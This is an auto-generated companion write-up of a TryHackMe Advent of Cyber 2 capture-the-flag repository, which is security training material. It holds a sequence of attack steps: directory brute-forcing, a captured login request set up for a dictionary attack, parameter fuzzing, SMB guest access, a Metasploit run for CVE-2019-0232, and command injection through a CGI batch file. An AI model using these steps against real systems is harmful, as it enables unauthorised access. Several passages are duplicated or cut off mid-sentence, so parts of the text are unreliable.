# AdventOfCyber2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3AFEC0AF74E7F52`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/AdventOfCyber2/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/AdventOfCyber2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

This likely wasn't the intention of the person who made the problem, but we can get the flag with a bit of directory discovery gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 Going there gets us to the site without logging in The flag is <REDACTED_FLAG>

## Concept

This likely wasn't the intention of the person who made the problem, but we can get the flag with a bit of directory discovery gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 Going there gets us to the site without logging in The flag is <REDACTED_FLAG>

## Objective

Reproduce the documented solution for AdventOfCyber2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1.Directory discovery
- 2.Dictionary Credential Attack
- Gobuster
- Fuzzing

## Tools

nmap, gobuster, dirb, burpsuite, sqlmap, wget, netcat, python, strings, file, exiftool, wireshark, hydra, radare2, smbclient, sherlock

## Phases

### recon: 1.Directory discovery

This likely wasn't the intention of the person who made the problem, but we can get the flag with a bit of directory discovery gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 Going there gets us to the site without logging in The flag is <REDACTED_FLAG>

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/
[+] Threads:        50
[+] Wordlist:       /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2020/12/03 19:55:47 Starting gobuster
===============================================================
/tracker (Status: 200)
/Tracker (Status: 200)
===============================================================
2020/12/03 20:04:10 Finished
===============================================================

### exploitation: 2.Dictionary Credential Attack

First, we can turn on burpsuite and our proxy and go to the link When we enter a test username and password, we get the following request: From here, we can do a dictionary attack in one of two ways:

Documented artifact:
POST /login HTTP/1.1
Host: {target_ip}
Content-Length: 28
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://{target_ip}
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Referer: http://{target_ip}/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9,ca;q=0.8
Connection: close

username=test&password=<REDACTED_SECRET>

### analysis: Gobuster

gobuster dir -u http://{target_ip} -w /usr/share/wordlists/dirb/common.txt -x php -t 20 There's a file in the directory called site-log.php

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}
[+] Threads:        20
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Extensions:     php
[+] Timeout:        10s
===============================================================
2020/12/05 02:53:24 Starting gobuster
===============================================================
/.htpasswd (Status: 403)
/.htpasswd.php (Status: 403)
/.htaccess (Status: 403)
/.htaccess.php (Status: 403)
/.hta (Status: 403)
/.hta.php (Status: 403)
/api (Status: 301)
/index.html (Status: 200)
/LICENSE (Status: 200)
/server-status (Status: 403)
===============================================================
2020/12/05 02:54:50 Finished
================================

### analysis: Fuzzing

We know from the challenge there's an a api that creates logs using dates with a format of YYYYMMDD Let's generate a wordlist with some potential dates: wfuzz -z file,dates.txt --hw 0 {target_ip}/api/site-log.php?date=FUZZ z file,dates.txt indicates that we're looking for files by replacing "FUZZ" witht the words in dates.txt hw 0 indicates that we don't want any responses with 0 words {target_ip}/api/site-log.php?date=FUZZ indicates the file we are requesting with "FUZZ" replacing what shou

```python
start_year = 2019
end_year = 2020

with open("dates.txt", "w") as fout:
	for year in range(start_year, end_year+1):
		for month in range(1,13):
			for day in range(1,32): # We don't have to worry about some minor inefficiencies in dates
				fout.write(f'{year}{month:02}{day:02}\n')
```

### analysis: Fuzzing (command 2)

We know from the challenge there's an a api that creates logs using dates with a format of YYYYMMDD Let's generate a wordlist with some potential dates: wfuzz -z file,dates.txt --hw 0 {target_ip}/api/site-log.php?date=FUZZ z file,dates.txt indicates that we're looking for files by replacing "FUZZ" witht the words in dates.txt hw 0 indicates that we don't want any responses with 0 words {target_ip}/api/site-log.php?date=FUZZ indicates the file we are requesting with "FUZZ" replacing what shou

Documented artifact:
********************************************************
* Wfuzz 2.4.5 - The Web Fuzzer                         *
********************************************************

Target: http://{target_ip}/api/site-log.php?date=FUZZ
Total requests: 744

===================================================================
ID           Response   Lines    Word     Chars       Payload                                                                                                     
===================================================================

000000707:   200        0 L      1 W      13 Ch       "20201125"                                                                                                  

Total time: 13.23737
Processed Requests: 744
Filtered Requests: 743
Requests/sec.: 56.20448

### recon: Nmap Scan

nmap -sV -sC {target_ip} -oN initial.nmap The server is likely running on ubuntu The site is hosting "TBFC's Internal Blog, which can be seen in the HTTP-TITLE nmap -Pn {target_ip} -oN ignoreICMP.nmap nmap -A -T4 -Pn {target_ip} -oN A typical Nmap scan is shown in Example 1. The only Nmap arguments used in this example are -A, to enable OS and version detection, script scanning, and traceroute

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-12-10 02:05 EST
Nmap scan report for {target_ip}
Host is up (0.11s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Apache httpd 2.4.29 ((Ubuntu))
|_http-generator: Hugo 0.78.2
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: TBFC&#39;s Internal Blog
2222/tcp open  ssh           OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 cf:c9:99:d0:5c:09:27:cd:a1:a8:1b:c2:b1:d5:ef:a6 (RSA)
|   256 4c:d4:f9:20:6b:ce:fc:62:99:54:7d:c2:b4:b2:f2:b2 (ECDSA)
|_  256 d0:e6:72:18:b5:20:89:75:d5:69:74:ac:cc:b8:3b:9b (ED25519)
3389/tcp open  ms-wbt-server xrdp
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 84.05 seconds
...
Starting Nmap 7.80 ( https://nmap.org ) at 2020-12-10 02:09 EST
Nmap scan report for {target_ip}
Host is up (0.11s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE
80/tcp   open  http
2222/tcp open  EtherNetIP-1
3389/tcp open  ms-wbt-server

Nmap done: 1 IP address (1 host

### analysis: smbmap

smbmap -H {target_ip} We can access the tbfc-santa share Let's do that with smbclient //{target_ip}/tbfc-santa and by pressing enter without a password dir shows us that theres a directory and a file We can download the file with get note_from_mcskidy.txt There's an empty directory called jingle-tunes Unfortunately, it doesn't look like there's anything interesting here

**Expected:** [+] Guest session   	IP: {target_ip}:445	Name: {target_ip}                                        
        Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	tbfc-hr                                           	NO ACCESS	tbfc-hr
	tbfc-it                                           	NO ACCESS	tbfc-it
	tbfc-santa                                        	READ, WRITE	tbfc-santa
	IPC$                                              	NO ACCESS	IPC Service (tbfc-smb server (Samba, Ubuntu))

### analysis: metasploit

Now, I totally would have used metasploit for this, but the machine kept dying on me

Documented artifact:
1. msfconsole
2. search 2019-0232
3. use exploit/windows/http/tomcat_cgi_cmdlineargs
4. options
5. set RHOST {target_ip}
6. set LHOST tun0
7. run
8. ls
9. cat flag1.txt

### analysis: manual

We know that ElfMcEager made a file called elfwhacker.bat This is probably in the /cgi-bin/ directory We know the machine is probably windows since it's a .bat file Going to http://{target_ip}:8080/cgi-bin/elfwhacker.bat shows us the output of his script That means we can go to http://{target_ip}:8080/cgi-bin/elfwhacker.bat?&dir to append the output of the dir command I opened burpsuite and turned on my proxy to intercept the request being made when this is sent to make it easier to play with co

Documented artifact:
GET /cgi-bin/elfwhacker.bat?&dir HTTP/1.1

Host: {target_ip}:8080
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9,ca;q=0.8
Connection: close

**Expected:** shows us the output of his script That means we can go to http://10.

### analysis: nmap

nmap -sC -sV {target_ip} -oN initial.nmap looking at the source code, we can see that there is a reference to /api/api_key

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-12-24 14:16 EST
Nmap scan report for {target_ip}
Host is up (0.20s latency).
Not shown: 999 closed ports
PORT     STATE SERVICE  VERSION
8000/tcp open  http-alt uvicorn
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.1 404 Not Found
|     date: Thu, 24 Dec 2020 19:16:27 GMT
|     server: uvicorn
|     content-length: 22
|     content-type: application/json
|     Connection: close
|     {"detail":"Not Found"}
|   GetRequest: 
|     HTTP/1.1 200 OK
|     date: Thu, 24 Dec 2020 19:16:21 GMT
|     server: uvicorn
|     content-type: text/html; charset=utf-8
|     content-length: 6992
|     last-modified: Mon, 23 Nov 2020 00:31:30 GMT
|     etag: 43d617909830c0d0a48bbbe8ea26ae39
|     Connection: close
|     
|     
|     
|     
|     
|     
|     Santa'

### analysis: radare

1. r2 -d ./challenge1 to disassemble the file 2. aa to analyze all flags 3. pdf @main to print the disassembled main function: eax is 1 at 0x00400b5f, which is then multiplied by local_ch, or 6 at 0x00400b62. Thus, eax is 6*1=6 before eax is set to 0 at 0x00400b69, local4h is set equal to eax at 0x00400b66, meaning it is 6

**Expected:** [0x00400a30]> pdf @main
            ;-- main:
/ (fcn) sym.main 35
|   sym.main ();
|           ; var int local_ch @ rbp-0xc
|           ; var int local_8h @ rbp-0x8
|           ; var int local_4h @ rbp-0x4
|              ; DATA XREF from 0x00400a4d (entry0)
|           0x00400b4d      55             push rbp
|           0x00400b4e      4889e5         mov rbp, rsp
|           0x00400b51      c745f4010000.  mov dword [local_ch], 1
|           0x00400b58      c745f8060000.  mov dword [local_8h], 6
|           0x00400b5f      8b45f4         mov eax, dword [local_ch]
|           0x00400b62      0faf45f8       imul eax, dword [local_8h]
|           0x00400b66      8945fc         mov dword [local_4h], eax
|           0x00400b69      b800000000     mov eax, 0
|           0x00400b6e      5d             pop rbp
\           0x00400b6f      c3             ret

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/AdventOfCyber2/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/AdventOfCyber2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
